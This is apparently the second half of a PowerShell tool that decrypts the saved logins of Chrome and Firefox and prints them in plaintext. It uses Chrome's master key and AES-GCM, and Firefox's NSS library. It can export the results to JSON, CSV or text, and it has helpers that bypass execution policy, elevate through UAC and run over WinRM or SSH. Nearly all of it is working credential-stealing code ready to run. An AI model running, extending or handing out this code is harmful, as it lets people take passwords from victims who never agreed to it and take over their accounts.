    catch {
        if ($VerboseMode) {
            $ivHex = ($iv | ForEach-Object { $_.ToString('X2') }) -join ''
            $ctHex = ($ct | ForEach-Object { $_.ToString('X2') }) -join ''
            $tagHex = ($tag | ForEach-Object { $_.ToString('X2') }) -join ''
            vlog "  AES-GCM FAILED: IV=$ivHex CT=$ctHex Tag=$tagHex"
        }
        return $null
    }
}

function Get-ChromePasswords {
    if (-not (Test-Path $CHROME_LS)) { err "Chrome not found: $CHROME_LS"; return @() }
    info "Decrypting Chrome master key..."
    try { $mk = Get-ChromeMasterKey; ok "Master key decrypted" }
    catch { err "Master key error: $_"; return @() }

    $profiles = Get-ChildItem $CHROME_UD -Directory -EA SilentlyContinue |
                Where-Object { Test-Path (Join-Path $_.FullName "Login Data") }
    info "Profiles: $($profiles.Count) found"

    $results = @()
    foreach ($prof in $profiles) {
        vlog "Profile: $($prof.Name)"
        $rows = Read-LoginData -DbPath (Join-Path $prof.FullName "Login Data")
        foreach ($row in $rows) {
            $pw = Decrypt-ChromeBlob -Raw $row.Blob -MK $mk
            if ($null -ne $pw) {
                $results += [PSCustomObject]@{
                    Profile=$prof.Name; URL=$row.URL; Username=$row.Username; Password=$pw
                }
            } else {
                if ($VerboseMode) {
                    $rawHex = ($row.Blob | ForEach-Object { $_.ToString('X2') }) -join ''
                    $flag = $row.Blob[3]
                    $prefix = [Text.Encoding]::ASCII.GetString($row.Blob[0..2])
                    vlog "  FAILED: URL=$($row.URL) Flag=$flag Prefix=$prefix Len=$($row.Blob.Length) Raw=$rawHex"
                }
            }
        }
    }
    return $results
}

# =============================================================================
# Firefox: NSS decryption
# =============================================================================
function Find-FirefoxInstall {
    foreach ($p in $FF_INSTALLS) {
        if (Test-Path (Join-Path $p "nss3.dll")) { return $p }
    }
    return $null
}

function Get-PEBitness([string]$Path) {
    if (-not (Test-Path -LiteralPath $Path)) { return $null }
    try {
        $bytes = [System.IO.File]::ReadAllBytes($Path)
        if ($bytes.Length -lt 0x40) { return $null }
        if ([BitConverter]::ToUInt16($bytes, 0) -ne 0x5A4D) { return $null }   # MZ
        $lfanew = [BitConverter]::ToInt32($bytes, 0x3C)
        if ($lfanew -le 0 -or ($lfanew + 6) -gt $bytes.Length) { return $null }
        if ([BitConverter]::ToUInt32($bytes, $lfanew) -ne 0x00004550) { return $null }  # PE\0\0
        $machine = [BitConverter]::ToUInt16($bytes, $lfanew + 4)
        if ($machine -eq 0x8664) { return 64 }   # AMD64
        if ($machine -eq 0x014C) { return 32 }   # I386
    } catch {}
    return $null
}

function NssDecrypt([string]$B64) {
    try { $raw = [Convert]::FromBase64String($B64) } catch { return $null }
    $buf  = New-Object byte[] $raw.Length
    [Array]::Copy($raw, $buf, $raw.Length)
    $h = [Runtime.InteropServices.GCHandle]::Alloc($buf, [Runtime.InteropServices.GCHandleType]::Pinned)
    try {
        $inp = New-Object CXW.SECITEM; $inp.type = 0; $inp.data = $h.AddrOfPinnedObject(); $inp.len = [uint32]$raw.Length
        $out = New-Object CXW.SECITEM
        if ([CXW.Nss]::PK11SDR_Decrypt([ref]$inp, [ref]$out, [IntPtr]::Zero) -ne 0) { return $null }
        if ($out.data -eq [IntPtr]::Zero -or $out.len -eq 0) { return $null }
        try {
            $plain = New-Object byte[] $out.len
            [Runtime.InteropServices.Marshal]::Copy($out.data, $plain, 0, [int]$out.len)
            return [Text.Encoding]::UTF8.GetString($plain)
        } finally { [CXW.Nss]::SECITEM_FreeItem([ref]$out, 0) }
    } finally { $h.Free() }
}

function Get-FirefoxPasswords {
    $ffPath = Find-FirefoxInstall
    if (-not $ffPath) { err "Firefox not found. Install Mozilla Firefox."; return @() }
    vlog "Firefox: $ffPath"

    # --- Architecture check ---------------------------------------------------
    $psBits = if ([IntPtr]::Size -eq 8) { 64 } else { 32 }
    $ffExe  = Join-Path $ffPath "firefox.exe"
    $ffNss  = Join-Path $ffPath "nss3.dll"
    $ffBits = Get-PEBitness $ffExe
    if (-not $ffBits) { $ffBits = Get-PEBitness $ffNss }
    if (-not $ffBits) { $ffBits = $psBits }
    vlog "PowerShell bitness: $psBits-bit, Firefox: $ffBits-bit"
    if ($psBits -ne $ffBits) {
        warn "Architecture mismatch: PowerShell is $psBits-bit, Firefox is $ffBits-bit."
        if ($ffBits -eq 32 -or $ffBits -eq 64) {
            warn "Relaunching with matching $ffBits-bit PowerShell..."
            if (-not (Invoke-WithMatchingPowerShell $ffBits)) {
                warn "NSS decryption may fail. Use matching bitness PowerShell (e.g. $env:WINDIR\SysWOW64\WindowsPowerShell\v1.0\powershell.exe for 32-bit)."
            }
        } else {
            warn "NSS decryption may fail. Use matching bitness PowerShell (e.g. $env:WINDIR\SysWOW64\WindowsPowerShell\v1.0\powershell.exe for 32-bit)."
        }
    }

    # --- Load NSS + NSPR dependency DLLs --------------------------------------
    $dlls = @("mozglue.dll", "nspr4.dll", "plc4.dll", "plds4.dll",
              "nss3.dll", "nssckbi.dll", "softokn3.dll")
    foreach ($dll in $dlls) {
        $dllPath = Join-Path $ffPath $dll
        if (Test-Path $dllPath) {
            $null = [CXW.K32]::LoadLibrary($dllPath)
            vlog "Loaded $dll"
        } else {
            vlog "$dll not found in $ffPath (may be optional)"
        }
    }
    [CXW.K32]::SetDllDirectory($ffPath) | Out-Null

    if (-not (Test-Path $FF_DIR)) { err "Firefox profiles not found: $FF_DIR"; return @() }
    $profiles = Get-ChildItem $FF_DIR -Directory |
                Where-Object { Test-Path (Join-Path $_.FullName "logins.json") }
    info "Profiles: $($profiles.Count) found"

    $results = @()
    foreach ($prof in $profiles) {
        $ret = [CXW.Nss]::NSS_Init($prof.FullName)
        if ($ret -ne 0) { warn "NSS_Init failed for $($prof.Name) - skipping"; continue }
        try {
            $logins = (Get-Content (Join-Path $prof.FullName "logins.json") -Raw | ConvertFrom-Json).logins
            foreach ($e in $logins) {
                $user = NssDecrypt $e.encryptedUsername
                $pw   = NssDecrypt $e.encryptedPassword
                if ($null -ne $pw) {
                    $results += [PSCustomObject]@{
                        Profile=$prof.Name; URL=$e.hostname
                        Username=if ($user) { $user } else { "" }
                        Password=$pw
                    }
                }
            }
        } finally { [CXW.Nss]::NSS_Shutdown() | Out-Null }
    }
    return $results
}

# =============================================================================
# Output helpers
# =============================================================================
function Print-Summary([string]$Disp, [int]$Profs, [int]$Total) {
    Write-Host ""
    head "  -- SUMMARY --"
    Write-Host ""
    Write-Host "  $("Browser".PadRight(10)): $Disp"
    Write-Host "  $("User".PadRight(10)): $env:USERNAME"
    Write-Host "  $("Profiles".PadRight(10)): $Profs"
    if ($Total -gt 0) { Write-Host "  $("Passwords".PadRight(10)): $E[92m[+] $Total$E[0m" }
    else              { Write-Host "  $("Passwords".PadRight(10)): $E[93m[!] 0$E[0m" }
    Write-Host ""
}

function Print-PwTable([object[]]$Rows) {
    if (-not $Rows -or $Rows.Count -eq 0) { return }
    $cols = @("Profile","URL","Username","Password")
    $w    = @{}; foreach ($c in $cols) { $w[$c] = $c.Length }
    foreach ($r in $Rows) { foreach ($c in $cols) { if ("$($r.$c)".Length -gt $w[$c]) { $w[$c] = "$($r.$c)".Length } } }
    $sep = "  "
    Write-Host ""
    head "  -- PASSWORDS --"
    Write-Host ""
    $hdr = ($cols | ForEach-Object { $_.PadRight($w[$_]) }) -join $sep
    $bar = ($cols | ForEach-Object { "-" * $w[$_] })        -join $sep
    Write-Host "$E[1m$hdr$E[0m"
    Write-Host "$E[2m$bar$E[0m"
    foreach ($r in $Rows) {
        $line = ($cols | ForEach-Object { "$($r.$_)".PadRight($w[$_]) }) -join $sep
        Write-Host $line
    }
    Write-Host ""
}

function Save-Output([object[]]$Rows, [string]$Path) {
    $ext = [IO.Path]::GetExtension($Path).ToLower()
    switch ($ext) {
        ".json" { $Rows | Select-Object Profile,URL,Username,Password | ConvertTo-Json -Depth 3 | Out-File $Path -Encoding UTF8 }
        ".csv"  { $Rows | Select-Object Profile,URL,Username,Password | Export-Csv $Path -NoTypeInformation -Encoding UTF8 }
        default {
            ($Rows | ForEach-Object {
                "Profile  : $($_.Profile)`nURL      : $($_.URL)`nUsername : $($_.Username)`nPassword : $($_.Password)`n$('-'*50)"
            }) | Out-File $Path -Encoding UTF8
        }
    }
    ok "Saved $($Rows.Count) password(s) -> $Path"
}

# =============================================================================
# Bitness / relaunch helpers
# =============================================================================
function Get-PowerShellExeForBits([int]$Bits) {
    if ($Bits -eq 32) {
        $candidates = @(
            (Join-Path $env:WINDIR "SysWOW64\WindowsPowerShell\v1.0\powershell.exe")
        )
    } else {
        $candidates = @(
            (Join-Path $env:WINDIR "Sysnative\WindowsPowerShell\v1.0\powershell.exe"),
            (Join-Path $env:WINDIR "System32\WindowsPowerShell\v1.0\powershell.exe")
        )
    }
    foreach ($exe in $candidates) {
        if (Test-Path $exe) { return $exe }
    }
    return $null
}

function Invoke-WithMatchingPowerShell([int]$Bits) {
    # Relaunch this script under PowerShell of the requested bitness.
    # On success the current script exits with the child's exit code.
    # Returns $false only when the relaunch could not be attempted.
    if ($env:CXW_RELAUNCHED_BITS -eq "$Bits") {
        warn "Already running after $Bits-bit relaunch; skipping re-launch."
        return $false
    }
    $exe = Get-PowerShellExeForBits $Bits
    if (-not $exe) {
        warn "No $Bits-bit PowerShell found under $env:WINDIR."
        return $false
    }

    $argList = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $PSCommandPath,
                 "-Browser", $Browser)
    if ($Output)      { $argList += @("-Output", $Output) }
    if ($VerboseMode) { $argList += "-VerboseMode" }
    if ($HideBanner)  { $argList += "-HideBanner" }
    if ($NoElevate)   { $argList += "-NoElevate" }
    if ($Bits -eq 32) { $argList += "-Use32Bit" }

    info "Relaunching with $Bits-bit PowerShell: $exe"
    $env:CXW_RELAUNCHED_BITS = "$Bits"
    try {
        & $exe @argList
        $code = $LASTEXITCODE
    } finally {
        Remove-Item Env:\CXW_RELAUNCHED_BITS -ErrorAction SilentlyContinue
    }
    exit $code
}

# =============================================================================
# Auto-elevation (WinRM-friendly)
# =============================================================================
# Force 32-bit PowerShell when requested (useful for 32-bit Firefox/NSS).
if ($Use32Bit -and [IntPtr]::Size -eq 8 -and $Browser -and -not $Help) {
    if (-not (Invoke-WithMatchingPowerShell 32)) {
        warn "Could not relaunch under 32-bit PowerShell - continuing as 64-bit."
    }
}

# Firefox only needs current-user privileges (NSS decrypt). Chrome v20/ABE needs
# Administrator + SYSTEM impersonation; Chrome v10/DPAPI works as current user.
$needAdmin = ($Browser -eq "chrome")
$isAdmin   = Test-IsAdmin

# Detect non-interactive session (WinRM / SSH / remoting) where a UAC prompt
# cannot appear and Start-Process -Verb RunAs would hang or silently fail.
$interactive = [Environment]::UserInteractive

if (-not $isAdmin -and $needAdmin) {
    if (-not $NoElevate -and $interactive) {
        warn "Not Administrator - attempting UAC elevation (Chrome v20/ABE requires it)..."
        $a = "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`" -Browser $Browser"
        if ($Output)      { $a += " -Output `"$Output`"" }
        if ($VerboseMode) { $a += " -VerboseMode" }
        if ($HideBanner)  { $a += " -HideBanner" }
        if ($Use32Bit)    { $a += " -Use32Bit" }
        try {
            $proc = Start-Process powershell.exe -Verb RunAs -ArgumentList $a -PassThru
            if ($proc) { $proc.WaitForExit() }
        } catch {
            warn "UAC elevation failed. Continuing as current user..."
        }
        exit 0
    } else {
        if ($NoElevate) { warn "Elevation suppressed (-NoElevate)." }
        else            { warn "Non-interactive session - UAC prompt cannot be shown." }
        warn "Running as $env:USERNAME - Chrome v20/App-Bound may fail; v10/DPAPI may still work."
    }
} elseif (-not $isAdmin -and -not $needAdmin -and -not $NoElevate) {
    $bname = @{ chrome="Google Chrome"; firefox="Mozilla Firefox" }[$Browser]
    info "Running as $env:USERNAME ($bname) - no elevation needed."
}

# =============================================================================
# Main
# =============================================================================
if (-not $HideBanner) { Write-Host $BANNER }

# Show help if -Help or no -Browser provided
$USAGE = @"
$E[1mUSAGE$E[0m
  .\chrome_xtract_win.ps1 -Browser <browser> [options]

$E[1mBROWSERS$E[0m
  chrome    Google Chrome
  firefox   Mozilla Firefox

$E[1mOPTIONS$E[0m
  -Browser    chrome or firefox  $E[91m(required)$E[0m
  -Output     Save to file (.json / .csv / .txt)
  -VerboseMode  Show debug output
  -HideBanner   Suppress the ASCII banner
  -NoElevate    Skip UAC elevation (useful over WinRM/SSH where no prompt can show)
  -Use32Bit     Force 32-bit PowerShell (SysWOW64) - useful for 32-bit Firefox/NSS
  -Help         Show this help message

$E[1mEXAMPLES$E[0m
  .\chrome_xtract_win.ps1 -Browser chrome
  .\chrome_xtract_win.ps1 -Browser firefox
  .\chrome_xtract_win.ps1 -Browser chrome -Output passwords.json
  .\chrome_xtract_win.ps1 -Browser firefox -Output passwords.csv
  .\chrome_xtract_win.ps1 -Browser chrome -VerboseMode -HideBanner
  .\chrome_xtract_win.ps1 -Browser firefox -NoElevate
  .\chrome_xtract_win.ps1 -Browser firefox -Use32Bit
"@

if ($Help -or -not $Browser) {
    Write-Host $USAGE
    exit 0
}

$disp = @{ chrome="Google Chrome"; firefox="Mozilla Firefox" }[$Browser]
info "Target : $E[1m$disp$E[0m"
vlog "Admin  : $(Test-IsAdmin)"
vlog "SYSTEM : $(Test-IsSystem)"

if ($Browser -eq "chrome") {
    $results   = Get-ChromePasswords
    $profCount = (Get-ChildItem $CHROME_UD -Directory -EA SilentlyContinue |
                  Where-Object { Test-Path (Join-Path $_.FullName "Login Data") }).Count
    Print-Summary -Disp $disp -Profs $profCount -Total $results.Count

} elseif ($Browser -eq "firefox") {
    $results   = Get-FirefoxPasswords
    $profCount = if (Test-Path $FF_DIR) {
        (Get-ChildItem $FF_DIR -Directory | Where-Object { Test-Path (Join-Path $_.FullName "logins.json") }).Count
    } else { 0 }
    Print-Summary -Disp $disp -Profs $profCount -Total $results.Count
}

if ($results.Count -gt 0) {
    Print-PwTable -Rows $results
    if ($Output) { Save-Output -Rows $results -Path $Output }
} else {
    warn "No saved passwords found."
}
